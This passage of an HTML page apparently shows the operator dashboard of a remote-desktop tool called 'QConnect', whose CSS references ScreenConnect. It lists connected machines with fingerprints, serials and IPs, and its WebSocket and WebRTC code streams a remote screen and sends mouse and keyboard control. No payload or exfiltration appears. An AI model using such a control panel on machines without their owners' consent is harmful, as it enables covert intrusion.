 box-shadow: 0 0 8px var(--success);
 animation: pulse 2s infinite;
 }

 @keyframes pulse {
 0% { box-shadow: 0 0 0 0 var(--success-glow); }
 70% { box-shadow: 0 0 0 6px transparent; }
 100% { box-shadow: 0 0 0 0 transparent; }
 }

 .session-actions {
 display: flex;
 gap: 12px;
 }

 .tool-btn {
 background: rgba(255,255,255,0.05);
 border: 1px solid var(--border-light);
 color: var(--text-main);
 width: 32px; height: 32px;
 border-radius: 6px;
 display: flex;
 justify-content: center;
 align-items: center;
 cursor: pointer;
 transition: all 0.2s;
 }

 .tool-btn:hover {
 background: rgba(255,255,255,0.1);
 }

 .tool-btn.end-session {
 color: #ef4444;
 background: rgba(239, 68, 68, 0.1);
 border-color: rgba(239, 68, 68, 0.2);
 width: auto;
 padding: 0 12px;
 font-size: 0.8rem;
 font-weight: 600;
 gap: 6px;
 }

 .tool-btn.end-session:hover {
 background: rgba(239, 68, 68, 0.2);
 }

 .video-screen {
 flex: 1;
 background: #020617;
 display: flex;
 justify-content: center;
 align-items: center;
 position: relative;
 overflow: hidden;
 background-image:
 radial-gradient(circle at center, #1e293b 0%, #020617 100%);
 }

 .connecting-state {
 text-align: center;
 color: var(--text-main);
 }

 .connecting-state i {
 font-size: 3rem;
 color: var(--accent);
 margin-bottom: 20px;
 animation: spin 2s linear infinite;
 }

 @keyframes spin {
 100% { transform: rotate(360deg); }
 }

 .connecting-state h2 {
 font-weight: 500;
 margin-bottom: 8px;
 }

 .connecting-state p {
 color: var(--text-muted);
 font-size: 0.9rem;
 }

 ::-webkit-scrollbar { width: 8px; }
 ::-webkit-scrollbar-track { background: var(--bg-base); }
 ::-webkit-scrollbar-thumb { background: var(--border); border-radius: 4px; }
 ::-webkit-scrollbar-thumb:hover { background: var(--text-muted); }



/* ==========================================
   SCREENCONNECT RESPONSIVE OVERRIDES
========================================== */

/* Keep desktop layout intact */
.sidebar {
    flex: 0 0 260px;
    min-width: 260px;
    height: 100vh;
    overflow-y: auto;
    transition: transform 0.28s ease;
}

.main-content {
    min-width: 0;
    flex: 1 1 auto;
}

.content-body {
    min-width: 0;
}

/* Sidebar toggle button */
.sidebar-toggle {
    display: none;
    width: 42px;
    height: 42px;
    flex: 0 0 42px;
    align-items: center;
    justify-content: center;
    background: var(--bg-surface);
    color: var(--text-main);
    border: 1px solid var(--border);
    border-radius: 8px;
    font-size: 18px;
    cursor: pointer;
}

/* Backdrop behind mobile sidebar */
.sidebar-backdrop {
    display: none;
}

/* Prevent grid columns from forcing overflow */
.stats-grid {
    grid-template-columns:
        repeat(auto-fit, minmax(min(100%, 220px), 1fr));
}

.table-header,
.table-row {
    min-width: 850px;
}

.data-panel {
    overflow-x: auto;
    -webkit-overflow-scrolling: touch;
}

/* Tablet */
@media (max-width: 900px) {
    .content-body {
        padding: 22px;
    }

    .top-header {
        padding: 0 20px;
    }

    .stats-grid {
        grid-template-columns: repeat(2, minmax(0, 1fr));
        gap: 12px;
    }
}

/* Mobile navigation */
@media (max-width: 760px) {
    body {
        display: flex;
        width: 100%;
        height: 100vh;
        height: 100dvh;
        overflow: hidden;
    }

    .sidebar {
        position: fixed;
        top: 0;
        left: 0;
        bottom: 0;
        width: 260px;
        min-width: 260px;
        height: 100vh;
        height: 100dvh;
        z-index: 2001;
        transform: translateX(-105%);
        visibility: hidden;
        box-shadow: none;
        overflow-y: auto;
        padding-top: 20px;
    }

    .sidebar.open {
        transform: translateX(0);
        visibility: visible;
        box-shadow: 15px 0 45px rgba(0, 0, 0, 0.5);
    }

    .sidebar-backdrop {
        display: block;
        position: fixed;
        inset: 0;
        z-index: 2000;
        background: rgba(0, 0, 0, 0.65);
        opacity: 0;
        visibility: hidden;
        pointer-events: none;
        transition: opacity 0.25s ease, visibility 0.25s ease;
    }

    .sidebar-backdrop.active {
        opacity: 1;
        visibility: visible;
        pointer-events: auto;
    }

    .sidebar-toggle {
        display: inline-flex;
    }

    .main-content {
        width: 100%;
        max-width: 100%;
        min-width: 0;
        height: 100vh;
        height: 100dvh;
        flex: 1 1 100%;
        overflow: hidden;
    }

    .top-header {
        min-height: 64px;
        height: auto;
        flex: 0 0 auto;
        padding: 10px 12px;
        gap: 10px;
        flex-wrap: wrap;
    }

    .search-bar {
        flex: 1 1 180px;
        width: auto;
        min-width: 0;
        padding: 10px 12px;
    }

    .header-actions {
        gap: 15px;
    }

    .content-body {
        flex: 1;
        min-height: 0;
        overflow-y: auto;
        padding: 16px 12px;
    }

    .page-title {
        font-size: 1.35rem;
        margin-bottom: 18px;
    }

    .stats-grid {
        grid-template-columns: repeat(2, minmax(0, 1fr));
        gap: 10px;
        margin-bottom: 20px;
    }

    .stat-card {
        padding: 15px;
        gap: 8px;
    }

    .stat-card .value {
        font-size: 1.8rem;
    }

    .panel-header {
        padding: 15px;
    }

    /* Remote session modal */
    .modal-overlay {
        width: 100%;
        height: 100%;
        height: 100dvh;
        padding: 0;
    }

    .session-container {
        width: 100%;
        height: 100%;
        height: 100dvh;
        max-height: 100dvh;
        border-radius: 0;
    }

    .session-toolbar {
        height: auto;
        min-height: 50px;
        padding: 8px 10px;
        flex-wrap: wrap;
        gap: 8px;
    }

    .session-title {
        min-width: 0;
        flex: 1 1 100%;
    }

    .session-actions {
        width: 100%;
        flex-wrap: wrap;
        gap: 7px;
    }

    .tool-btn {
        min-height: 38px;
        width: 38px;
        height: 38px;
    }

    .tool-btn.end-session {
        width: auto;
        min-height: 38px;
    }

    .video-screen {
        flex: 1;
        min-height: 0;
        width: 100%;
    }
}

/* Very small phones */
@media (max-width: 380px) {
    .content-body {
        padding: 12px 8px;
    }

    .stat-card {
        padding: 11px;
    }

    .stat-card .title {
        font-size: 0.68rem;
        letter-spacing: 0.5px;
    }

    .stat-card .value {
        font-size: 1.5rem;
    }

    .session-actions {
        gap: 5px;
    }
}

 </style>
</head>
<body>

 <!-- Sidebar -->
 <aside class="sidebar">
 <div class="logo-area">
 <i class="fa-solid fa-layer-group"></i> QConnect
 </div>
 <div class="nav-menu">
 <a href="#" class="nav-item active"><i class="fa-solid fa-desktop"></i> Machines</a>
 <a href="#" class="nav-item"><i class="fa-solid fa-users"></i> Users</a>
 <a href="#" class="nav-item"><i class="fa-solid fa-network-wired"></i> Networks</a>
 <a href="#" class="nav-item"><i class="fa-solid fa-chart-pie"></i> Analytics</a>
 <a href="#" class="nav-item"><i class="fa-solid fa-gear"></i> Settings</a>
 </div>
 <div class="build-btn-container">
<button class="build-btn" onclick="openNewSession()">
<i class="fa-solid fa-hand-pointer"></i> Take Control
</button>
 </div>
 </aside>
 <div class="sidebar-backdrop" id="sidebarBackdrop"></div>

 <!-- Main Content -->
 <main class="main-content">

 <!-- Header -->
 <header class="top-header">
 <button
    type="button"
    class="sidebar-toggle"
    id="sidebarToggle"
    aria-label="Toggle navigation"
    aria-expanded="false">
    <i class="fa-solid fa-bars"></i>
</button>
 <div class="search-bar">
 <i class="fa-solid fa-magnifying-glass"></i>
 <input type="text" placeholder="Search connected machines..." id="searchInput" onkeyup="filterTable()">
 </div>
 <div class="header-actions">
 <i class="fa-regular fa-bell"></i>
 <i class="fa-regular fa-circle-question"></i>
 <div style="width: 32px; height: 32px; border-radius: 50%; background: var(--accent); display: flex; align-items: center; justify-content: center; color: white; font-weight: bold; font-size: 0.8rem; cursor: pointer;">
 QC
 </div>
 </div>
 </header>

 <!-- Dashboard Body -->
 <div class="content-body">
 <h1 class="page-title">Guest Connected</h1>

 <!-- Stats Row -->
 <div class="stats-grid">
 <div class="stat-card">
 <span class="title">Total Users</span>
 <span class="value" id="totalUsers">0</span>
 </div>
 <div class="stat-card">
 <span class="title">Currently Online</span>
 <span class="value online" id="onlineUsers">0</span>
 </div>
 <div class="stat-card">
 <span class="title">Offline</span>
 <span class="value" id="offlineUsers">0</span>
 </div>
 <div class="stat-card">
 <span class="title">Active Sessions</span>
 <span class="value accent" id="activeSessions">0</span>
 </div>
 </div>

 <!-- Data Table -->
 <div class="data-panel">
 <div class="panel-header">
 <span>Computer Directory</span>
 <i class="fa-solid fa-filter" style="cursor: pointer; color: var(--text-muted);"></i>
 </div>

 <div class="table-header">
 <div></div>
 <div>Computer Name</div>
 <div>Fingerprint</div>
 <div>OS / User</div>
 <div>Last Seen</div>
 <div>Status</div>
 </div>

 <div id="table-body">
 <!-- Rows will be populated by JS -->
 </div>
 </div>
 </div>
 </main>

<!-- REMOTE SESSION MODAL -->
<!-- REMOTE SESSION MODAL -->
<div class="modal-overlay" id="sessionModal" onclick="closeSession(event)">
    <div class="session-container" onclick="event.stopPropagation()">

        <!-- Modal Toolbar -->
        <div class="session-toolbar">
            <div class="session-title">
                <div class="dot"></div>
                <span id="modalMachineName">Connecting...</span>
            </div>
            <div class="session-actions">
                <button class="tool-btn" title="Full Screen" onclick="toggleFullScreen()">
                    <i class="fa-solid fa-expand"></i>
                </button>
                <button class="tool-btn" title="Send Keys" onclick="focusInput()">
                    <i class="fa-solid fa-keyboard"></i>
                </button>
                <button class="tool-btn" title="Screenshot" onclick="takeScreenshot()">
                    <i class="fa-solid fa-camera"></i>
                </button>
                <button
    class="tool-btn"
    id="takeControlButton"
    onclick="requestControl(event)"
>
    <i class="fa-solid fa-hand-pointer"></i> Take Control
</button>
                <button class="tool-btn end-session" onclick="closeSession(event)">
                    <i class="fa-solid fa-power-off"></i> End Session
                </button>
            </div>
        </div>

        <!-- Modal Video Screen -->
        <div class="video-screen" id="videoScreenContainer" style="position: relative; width: 100%; height: 100%; overflow: hidden; background: #000;">
            
            <!-- Connecting State -->
            <div class="connecting-state" id="connectingState" style="position: absolute; top: 0; left: 0; width: 100%; height: 100%; display: flex; flex-direction: column; align-items: center; justify-content: center; z-index: 5; background: rgba(0,0,0,0.8); color: white;">
                <i class="fa-solid fa-circle-notch fa-spin fa-3x"></i>
                <h2 style="margin-top: 10px;">Establishing Secure Connection</h2>
                <p>Handshaking with remote machine...</p>
            </div>

            <!-- Canvas Stream Display -->
            <canvas id="screenCanvas" 
                style="
                    width: 100%; 
                    height: 100%; 
                    object-fit: contain; /* Use 'cover' if you want to fill even with cropping */
                    background: #111; 
                    display: block;
                    position: absolute;
                    top: 0;
                    left: 0;
                    z-index: 1;
                ">
            </canvas>
 
            <!-- Cursor Overlay -->
            <div id="cursorOverlay" style="
                position: absolute;
                top: 0;
                left: 0;
                width: 24px;
                height: 24px;
                pointer-events: none;
                z-index: 10;
                display: none;
                background-image: url('data:image/svg+xml;utf8,<svg xmlns=%22http://www.w3.org/2000/svg%22 width=%2224%22 height=%2224%22 viewBox=%220 0 24 24%22 fill=%22white%22 stroke=%22black%22 stroke-width=%221%22><path d=%22M5.5 3l12 12-4 1-5 5-3-3 5-5-1-4z%22/></svg>');
                background-size: contain;
                background-repeat: no-repeat;
            "></div>
        </div>

    </div>
</div>

<script>

(() => {
    const sidebar = document.querySelector('.sidebar');
    const toggle = document.getElementById('sidebarToggle');
    const backdrop = document.getElementById('sidebarBackdrop');

    if (!sidebar || !toggle || !backdrop) return;

    function openSidebar() {
        sidebar.classList.add('open');
        backdrop.classList.add('active');
        toggle.setAttribute('aria-expanded', 'true');
        document.body.classList.add('sidebar-open');
    }

    function closeSidebar() {
        sidebar.classList.remove('open');
        backdrop.classList.remove('active');
        toggle.setAttribute('aria-expanded', 'false');
        document.body.classList.remove('sidebar-open');
    }

    toggle.addEventListener('click', () => {
        if (sidebar.classList.contains('open')) {
            closeSidebar();
        } else {
            openSidebar();
        }
    });

    backdrop.addEventListener('click', closeSidebar);

    document.addEventListener('keydown', event => {
        if (event.key === 'Escape') {
            closeSidebar();
        }
    });

    sidebar.querySelectorAll('.nav-item').forEach(item => {
        item.addEventListener('click', () => {
            if (window.innerWidth <= 760) {
                closeSidebar();
            }
        });
    });

    window.addEventListener('resize', () => {
        if (window.innerWidth > 760) {
            closeSidebar();
        }
    });
})();

    // --- FULL SCREEN LOGIC ---
    function toggleFullScreen() {
        const container = document.getElementById('videoScreenContainer');
        if (!document.fullscreenElement) {
            if (container.requestFullscreen) {
                container.requestFullscreen();
            } else if (container.webkitRequestFullscreen) {
                container.webkitRequestFullscreen();
            } else if (container.msRequestFullscreen) {
                container.msRequestFullscreen();
            }
        } else {
            if (document.exitFullscreen) {
                document.exitFullscreen();
            } else if (document.webkitExitFullscreen) {
                document.webkitExitFullscreen();
            } else if (document.msExitFullscreen) {
                document.msExitFullscreen();
            }
        }
    }

    // --- KEYBOARD INPUT FOCUS ---
    function focusInput() {
        // Focus on the canvas or the container to capture keyboard events
        const canvas = document.getElementById('screenCanvas');
        canvas.focus();
        console.log("Keyboard input focused on remote session");
    }

/* ==========================================
   REMOTE MOUSE / TOUCH / KEYBOARD INPUT
========================================== */

screenCanvas.style.touchAction = 'none';
screenCanvas.tabIndex = 0;

function sendRemoteInput(action, values = {}) {
    const targetId = activeTargetId;
    const session = targetId ? sessions[targetId] : null;
    const channel = session?.channel;

    if (!channel || channel.readyState !== 'open') return;

    if (channel.bufferedAmount > 65536) return;

    try {
        channel.send(JSON.stringify({
            type: 'input',
            action,
            ...values
        }));
    } catch (error) {
        logAdmin('[INPUT] Send failed:', error.message);
    }
}

function getRemoteScreenCoordinates(event) {
    const rect = screenCanvas.getBoundingClientRect();

    const imageWidth = screenCanvas.width;
    const imageHeight = screenCanvas.height;

    if (!imageWidth || !imageHeight || !rect.width || !rect.height) {
        return null;
    }

    // Calculate the actual image area using object-fit: contain.
    const scale = Math.min(
        rect.width / imageWidth,
        rect.height / imageHeight
    );

    const displayedWidth = imageWidth * scale;
    const displayedHeight = imageHeight * scale;

    const offsetX = (rect.width - displayedWidth) / 2;
    const offsetY = (rect.height - displayedHeight) / 2;

    const localX = event.clientX - rect.left - offsetX;
    const localY = event.clientY - rect.top - offsetY;

    if (
        localX < 0 || localY < 0 ||
        localX > displayedWidth ||
        localY > displayedHeight
    ) return null;

    return {
        x: Math.round(localX / scale),
        y: Math.round(localY / scale)
    };
}

function remoteMouseButton(button) {
    if (button === 0) return 'left';
    if (button === 1) return 'middle';
    if (button === 2) return 'right';
    return null;
}

screenCanvas.addEventListener('contextmenu', event => {
    event.preventDefault();
});

screenCanvas.addEventListener('pointerdown', event => {
    event.preventDefault();

    focusInput();

    try {
        screenCanvas.setPointerCapture(event.pointerId);
    } catch (_) {}

    const point = getRemoteScreenCoordinates(event);
    if (!point) return;

    sendRemoteInput('mouse_move', point);

    const button = remoteMouseButton(event.button);

    if (button) {
        sendRemoteInput('mouse_down', { button });
    }
});

screenCanvas.addEventListener('pointermove', event => {
    const point = getRemoteScreenCoordinates(event);
    if (!point) return;

    sendRemoteInput('mouse_move', point);
});

function releaseRemotePointer(event) {
    const button = remoteMouseButton(event.button);

    if (button) {
        sendRemoteInput('mouse_up', { button });
    }
}

screenCanvas.addEventListener('pointerup', releaseRemotePointer);
screenCanvas.addEventListener('pointercancel', () => {
    sendRemoteInput('release_all');
});

screenCanvas.addEventListener('lostpointercapture', () => {
    sendRemoteInput('release_all');
});

screenCanvas.addEventListener('wheel', event => {
    event.preventDefault();

    const delta = Math.max(
        -1200,
        Math.min(1200, Math.round(-event.deltaY))
    );

    if (delta) {
        sendRemoteInput('mouse_wheel', { delta });
    }
}, { passive: false });

function getRemoteVirtualKey(event) {
    const code = event.code || '';

    if (code.startsWith('Key')) {
        return code.charCodeAt(3);
    }

    if (code.startsWith('Digit')) {
        return code.charCodeAt(5);
    }

    if (code.startsWith('Numpad')) {
        const digit = code.substring(6);
        if (/^[0-9]$/.test(digit)) return 96 + Number(digit);
    }

    const keys = {
        Space: 32,
        Enter: 13,
        Escape: 27,
        Backspace: 8,
        Tab: 9,
        Delete: 46,
        Insert: 45,
        Home: 36,
        End: 35,
        PageUp: 33,
        PageDown: 34,
        ArrowLeft: 37,
        ArrowUp: 38,
        ArrowRight: 39,
        ArrowDown: 40,
        ShiftLeft: 16,
        ShiftRight: 16,
        ControlLeft: 17,
        ControlRight: 17,
        AltLeft: 18,
        AltRight: 18,
        CapsLock: 20,
        F1: 112, F2: 113, F3: 114, F4: 115,
        F5: 116, F6: 117, F7: 118, F8: 119,
        F9: 120, F10: 121, F11: 122, F12: 123
    };

    return keys[code] || null;
}

screenCanvas.addEventListener('keydown', event => {
    const vk = getRemoteVirtualKey(event);
    if (!vk) return;

    event.preventDefault();

    sendRemoteInput('key_down', { vk });
});

screenCanvas.addEventListener('keyup', event => {
    const vk = getRemoteVirtualKey(event);
    if (!vk) return;

    event.preventDefault();

    sendRemoteInput('key_up', { vk });
});

window.addEventListener('blur', () => {
    sendRemoteInput('release_all');
});


    // --- SCREENSHOT LOGIC (CANVAS BASED) ---
    function takeScreenshot() {
        const canvas = document.getElementById('screenCanvas');
        
        // Check if canvas has data
        if (canvas.width > 0 && canvas.height > 0) {
            const link = document.createElement('a');
            link.download = 'screenshot_' + new Date().getTime() + '.png';
            link.href = canvas.toDataURL('image/png');
            link.click();
        } else {
            alert("No video stream available to screenshot.");
        }
    }

    // --- OPTIONAL: Handle Full Screen Change Events ---
    document.addEventListener('fullscreenchange', () => {
        const container = document.getElementById('videoScreenContainer');
        if (document.fullscreenElement) {
            console.log("Entered Full Screen");
        } else {
            console.log("Exited Full Screen");
        }
    });
</script>


<!-- Interactive JavaScript -->

<script>

/* ==========================================
   ADMIN REMOTE DESKTOP CONTROLLER
   Corrected WebSocket + WebRTC + Canvas
========================================== */

const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
const wsUrl = protocol + '//' + window.location.host + '/';
const ws = new WebSocket(wsUrl);

// ==========================================
// WEBRTC ICE CONFIGURATION
// ==========================================

const ICE_CONFIGURATION = {
    iceServers: [
        {
            urls: 'stun:stun.l.google.com:19302'
        },
        {
            urls: 'stun:stun1.l.google.com:19302'
        }
    ]
};

let users = {};
let sessions = {};

const cursorOverlay = document.getElementById('cursorOverlay');
const screenCanvas = document.getElementById('screenCanvas');
const connectingState = document.getElementById('connectingState');
const sessionTitle = document.querySelector('.session-title');

let activeTargetId = null;
let frameReceived = false;

// ==========================================
// LOGGING
// ==========================================

function logAdmin(message, details = '') {
    console.log('[ADMIN DEBUG]', message, details);
}

function sendAdminMessage(payload) {
    if (ws.readyState !== WebSocket.OPEN) {
        logAdmin('WebSocket is not open. Message not sent:', payload.type);
        return false;
    }

    ws.send(JSON.stringify(payload));
    return true;
}

// ==========================================
// WEBSOCKET CONNECTION
// ==========================================

ws.onopen = () => {
    logAdmin('WebSocket connected.');

    sendAdminMessage({
        type: 'register_admin'
    });
};

ws.onerror = (error) => {
    console.error('[ADMIN WS] Connection error:', error);
};

ws.onclose = (event) => {
    logAdmin('WebSocket connection closed.', {
        code: event.code,
        reason: event.reason
    });
};

// ==========================================
// SINGLE PERMANENT MESSAGE HANDLER
// ==========================================

ws.onmessage = async (event) => {
    let data;

    try {
        data = JSON.parse(event.data);
    } catch (error) {
        console.error('[ADMIN WS] Invalid JSON:', error);
        return;
    }

    logAdmin('Received message:', data.type);

    try {
        switch (data.type) {

            case 'registered':
                ws.isAdmin = true;
                logAdmin('Administrator registered successfully.');
                break;

            case 'init_users':
                users = {};

                (data.users || []).forEach(user => {
                    users[user.id] = {
                        status: user.status === 'Online' ? 'Online' : 'Offline',
                        info: {
                            os: user.os,
                            user: user.user
                        },
                        lastSeen: user.last_seen
                            ? user.last_seen
                            : null,
                        sessionActive: false,
                        serialNumber: user.serial_number || 'N/A',
                        ip: user.ip || 'Unknown',
                        fingerprint: user.fingerprint || 'N/A'
                    };
                });

                renderUsers();
                logAdmin('User list initialized:', Object.keys(users).length);
                break;

                case 'join_ack': {
    const targetId = data.targetId || data.id;
    const session = sessions[targetId];

    if (!session || !data.sessionId) {
        logAdmin('[JOIN ACK] Missing session or sessionId:', {
            targetId,
            sessionId: data.sessionId
        });
        break;
    }

    session.sessionId = String(data.sessionId);

    logAdmin('[JOIN ACK] Session ID stored:', {
        targetId,
        sessionId: session.sessionId
    });

    break;
}

            case 'user_update': {
                const id = data.id;
                if (!id) break;

                if (!users[id]) {
                    users[id] = {
                        sessionActive: false,
                        serialNumber: 'N/A',
                        ip: 'Unknown',
                        fingerprint: 'N/A'
                    };
                }

                // Respect the actual status supplied by the server.
users[id].status =
    data.status ||
    data.info?.status ||
    'Online';

users[id].info = data.info || users[id].info || {};
users[id].lastSeen = data.lastSeen || Date.now();

                users[id].serialNumber =
                    data.info?.serialNumber || users[id].serialNumber;

                users[id].ip =
                    data.info?.ip || users[id].ip;

                users[id].fingerprint =
                    data.info?.fingerprint || users[id].fingerprint;

                renderUsers();
                break;
            }

            case 'heartbeat':
    if (users[data.id]) {
        // Heartbeat updates Last Seen only.
        // Connection status is controlled by server status events.
        users[data.id].lastSeen = data.lastSeen || Date.now();
        renderUsers();
    }
    break;
            case 'refresh_users':
                sendAdminMessage({
                    type: 'register_admin'
                });
                break;

            case 'offer':
                await handleRemoteOffer(data);
                break;

            case 'candidate':
            case 'candidate_from_agent':
                await handleRemoteCandidate(data);
                break;

            default:
                logAdmin('Unhandled server message:', data.type);
                break;
        }
    } catch (error) {
        console.error('[ADMIN] Message handling error:', error);
    }
};

// ==========================================
// RENDER USERS - NO HTML TEMPLATE LITERALS
// ==========================================

function renderUsers() {
    const tableBody = document.getElementById('table-body');

    if (!tableBody) {
        console.error('[ADMIN] #table-body not found.');
        return;
    }

    tableBody.replaceChildren();

    const entries = Object.entries(users);

    let onlineCount = 0;
    let offlineCount = 0;
    let activeCount = 0;

    entries.forEach(([id, user]) => {
        if (user.status === 'Online') {
            onlineCount++;
        } else {
            offlineCount++;
        }

        if (user.sessionActive || sessions[id]) {
            activeCount++;
        }
    });

    const setText = (elementId, value) => {
        const element = document.getElementById(elementId);
        if (element) element.textContent = String(value);
    };

    setText('totalUsers', entries.length);
    setText('onlineUsers', onlineCount);
    setText('offlineUsers', offlineCount);
    setText('activeSessions', activeCount);

    entries.forEach(([id, user]) => {
        const row = document.createElement('div');
        row.className = 'table-row';
        row.dataset.userId = id;

        const checkbox = document.createElement('div');
        checkbox.className = 'custom-checkbox';

        const machineInfo = document.createElement('div');
        machineInfo.className = 'machine-info';

        const name = document.createElement('div');
        name.className = 'name';

        const desktopIcon = document.createElement('i');
        desktopIcon.className = 'fa-solid fa-desktop';

        const nameText = document.createElement('span');
        nameText.textContent = id;

        name.append(desktopIcon, nameText);

        const company = document.createElement('div');
        company.className = 'company';

        const os = user.info?.os || 'Unknown OS';
        const username = user.info?.user || 'Unknown User';

        company.textContent = os + ' | ' + username;

        machineInfo.append(name, company);

        const fingerprint = document.createElement('div');
        fingerprint.className = 'fingerprint';
        fingerprint.style.fontSize = '.8rem';
        fingerprint.style.color = 'var(--text-muted)';
        fingerprint.style.wordBreak = 'break-all';
        fingerprint.textContent = user.fingerprint || 'N/A';

        const usernameElement = document.createElement('div');
        usernameElement.className = 'username';
        usernameElement.style.fontSize = '.85rem';
        usernameElement.textContent = username;

        const lastSeen = document.createElement('div');
        lastSeen.className = 'last-seen';
        lastSeen.style.fontSize = '.85rem';
        lastSeen.textContent = user.lastSeen
            ? new Date(user.lastSeen).toLocaleString()
            : 'Never';

        const statusContainer = document.createElement('div');
        statusContainer.className = 'status';

        const statusDot = document.createElement('div');
        statusDot.className = 'status-dot';

        const status = user.status || 'Offline';
        statusDot.classList.add(status.toLowerCase());

        const statusText = document.createElement('span');
        statusText.textContent = status;

        statusContainer.append(statusDot, statusText);

        row.append(
            checkbox,
            machineInfo,
            fingerprint,
            usernameElement,
            lastSeen,
            statusContainer
        );

        row.addEventListener('click', () => {
            openNewSession(id);
        });

        tableBody.appendChild(row);
    });
}

// ==========================================
// OPEN REMOTE SESSION
// ==========================================

function openNewSession(targetId = null) {

    if (!targetId) return;

    if (ws.readyState !== WebSocket.OPEN) {
        alert('Administrator connection is not ready.');
        return;
    }

    if (sessions[targetId]) {

    const existingSession = sessions[targetId];

    const peerReady =
        existingSession.pc &&
        existingSession.pc.connectionState === 'connected';

    const channelReady =
        existingSession.channel &&
        existingSession.channel.readyState === 'open';

    if (!peerReady || !channelReady) {

        logAdmin('[SESSION REUSE] Existing transport is not healthy:', {
            targetId,
            peerState: existingSession.pc?.connectionState,
            channelState: existingSession.channel?.readyState
        });

        return;
    }

    logAdmin('[SESSION REUSE] Reusing existing WebRTC connection:', targetId);

    activeTargetId = targetId;
    frameReceived = false;

    if (users[targetId]) {
        users[targetId].sessionActive = true;
    }

    const modal = document.getElementById('sessionModal');

    if (modal) {
        modal.classList.add('active');
    }

    const machineName = document.getElementById('modalMachineName');

    if (machineName) {
        machineName.textContent = 'Connected to ' + targetId;
    }

    if (sessionTitle) {
        sessionTitle.classList.add('connected');
    }

    if (connectingState) {
        connectingState.style.display = 'none';
    }

    if (cursorOverlay) {
        cursorOverlay.style.display = 'block';
    }

    renderUsers();

    logAdmin('[SESSION REUSE] Existing DataChannel remains open:', {
        targetId,
        channelState: existingSession.channel.readyState,
        peerState: existingSession.pc.connectionState
    });

    return;
}

    activeTargetId = targetId;
    frameReceived = false;

    const modal = document.getElementById('sessionModal');

    if (modal) {
        modal.classList.add('active');
    }

    if (users[targetId]) {
        users[targetId].sessionActive = true;
    }

    const machineName = document.getElementById('modalMachineName');

    if (machineName) {
        machineName.textContent = 'Connecting to ' + targetId;
    }

    if (sessionTitle) {
        sessionTitle.classList.remove('connected');
    }

    if (connectingState) {
        connectingState.style.display = 'flex';

        const heading = connectingState.querySelector('h2');
        const paragraph = connectingState.querySelector('p');

        if (heading) heading.textContent = 'Establishing Secure Connection';
        if (paragraph) paragraph.textContent =
            'Handshaking with remote machine...';
    }

    if (screenCanvas) {
        const ctx = screenCanvas.getContext('2d');

        ctx.fillStyle = '#05080e';
        ctx.fillRect(0, 0, screenCanvas.width, screenCanvas.height);
    }

    renderUsers();

    logAdmin('Creating PeerConnection:', targetId);

    const pc = new RTCPeerConnection({
        iceServers: [
            { urls: 'stun:stun.l.google.com:19302' },
            { urls: 'stun:stun1.l.google.com:19302' }
        ]
    });

    const session = {
        pc,
        adminWs: ws,
        candidates: [],
        channel: null,
        connected: false,
        frameCount: 0
    };

    sessions[targetId] = session;

    // CENTRAL WEBRTC DIAGNOSTIC REPORTER
session.reportDiagnostic = (eventName, extra = {}) => {
    const details = {
        event: eventName,
        targetId,
        channelState: session.channel?.readyState || 'not-created',
        peerState: pc.connectionState,
        iceState: pc.iceConnectionState,
        signalingState: pc.signalingState,
        websocketState: ws.readyState,
        timestamp: new Date().toISOString(),
        ...extra
    };

    logAdmin('[WEBRTC DIAGNOSTIC]', details);

    sendAdminMessage({
        type: 'admin_webrtc_diagnostic',
        details
    });
};

pc.oniceconnectionstatechange = () => {
    session.reportDiagnostic('ICE_STATE_CHANGED');

    if (pc.iceConnectionState === 'failed') {
        session.reportDiagnostic('ICE_FAILED');
        showSessionError('WebRTC ICE connection failed.');
    }

    if (pc.iceConnectionState === 'disconnected') {
        session.reportDiagnostic('ICE_DISCONNECTED');
    }
};

pc.onconnectionstatechange = () => {
    session.reportDiagnostic('PEER_CONNECTION_STATE_CHANGED');

    if (pc.connectionState === 'connected') {
        session.connected = true;
    }

    if (pc.connectionState === 'failed') {
        session.reportDiagnostic('PEER_CONNECTION_FAILED');
        showSessionError('Remote connection failed.');
    }

    if (pc.connectionState === 'closed') {
        session.reportDiagnostic('PEER_CONNECTION_CLOSED');
    }
};

pc.onsignalingstatechange = () => {
    session.reportDiagnostic('SIGNALING_STATE_CHANGED');
};

    pc.onicecandidate = (event) => {
        if (!event.candidate) return;

        logAdmin('Sending administrator ICE candidate.');

        sendAdminMessage({
            type: 'candidate',
            targetId,
            sessionId: session.sessionId,
            candidate: event.candidate

        });

    };

    pc.ondatachannel = (event) => {
    const channel = event.channel;

    session.channel = channel;
    channel.binaryType = 'arraybuffer';

const reportChannel = (eventName, extra = {}) => {
    session.reportDiagnostic(eventName, {
        channelLabel: channel.label,
        channelId: channel.id,
        channelState: channel.readyState,
        ...extra
    });
};

    reportChannel('DATA_CHANNEL_RECEIVED');

    channel.onopen = () => {
        reportChannel('DATA_CHANNEL_OPEN');
    };

 // ==========================================
// DATA CHANNEL CLOSE DIAGNOSTICS
// ==========================================

let adminChannelCloseCall = null;
let adminPeerCloseCall = null;

// Detect an explicit local DataChannel.close() call.
try {
    const originalChannelClose = channel.close.bind(channel);

    channel.close = (...args) => {
        adminChannelCloseCall = {
            timestamp: new Date().toISOString(),
            stack: new Error('Local channel.close() call').stack
        };

        reportChannel('DATA_CHANNEL_CLOSE_CALLED_LOCALLY', {
            ...adminChannelCloseCall
        });

        return originalChannelClose(...args);
    };
} catch (error) {
    reportChannel('CHANNEL_CLOSE_INSTRUMENTATION_FAILED', {
        error: error.message
    });
}

// Detect an explicit local PeerConnection.close() call.
try {
    const originalPeerClose = pc.close.bind(pc);

    pc.close = (...args) => {
        adminPeerCloseCall = {
            timestamp: new Date().toISOString(),
            stack: new Error('Local pc.close() call').stack
        };

        reportChannel('PEER_CONNECTION_CLOSE_CALLED_LOCALLY', {
            ...adminPeerCloseCall
        });

        return originalPeerClose(...args);
    };
} catch (error) {
    reportChannel('PEER_CLOSE_INSTRUMENTATION_FAILED', {
        error: error.message
    });
}

// Record the complete state when the channel closes.
channel.onclose = (event) => {

    let closeAssessment = 'REMOTE_PEER_OR_UNDERLYING_TRANSPORT';

    if (adminChannelCloseCall) {
        closeAssessment = 'LOCAL_CHANNEL_CLOSE_CALL';
    } else if (adminPeerCloseCall) {
        closeAssessment = 'LOCAL_PEER_CONNECTION_CLOSE_CALL';
    }

    reportChannel('DATA_CHANNEL_CLOSED', {

        closeAssessment,

        localChannelCloseCall: adminChannelCloseCall,
        localPeerCloseCall: adminPeerCloseCall,

        closeEventType: event?.type || null,
        closeEventTrusted: event?.isTrusted ?? null,
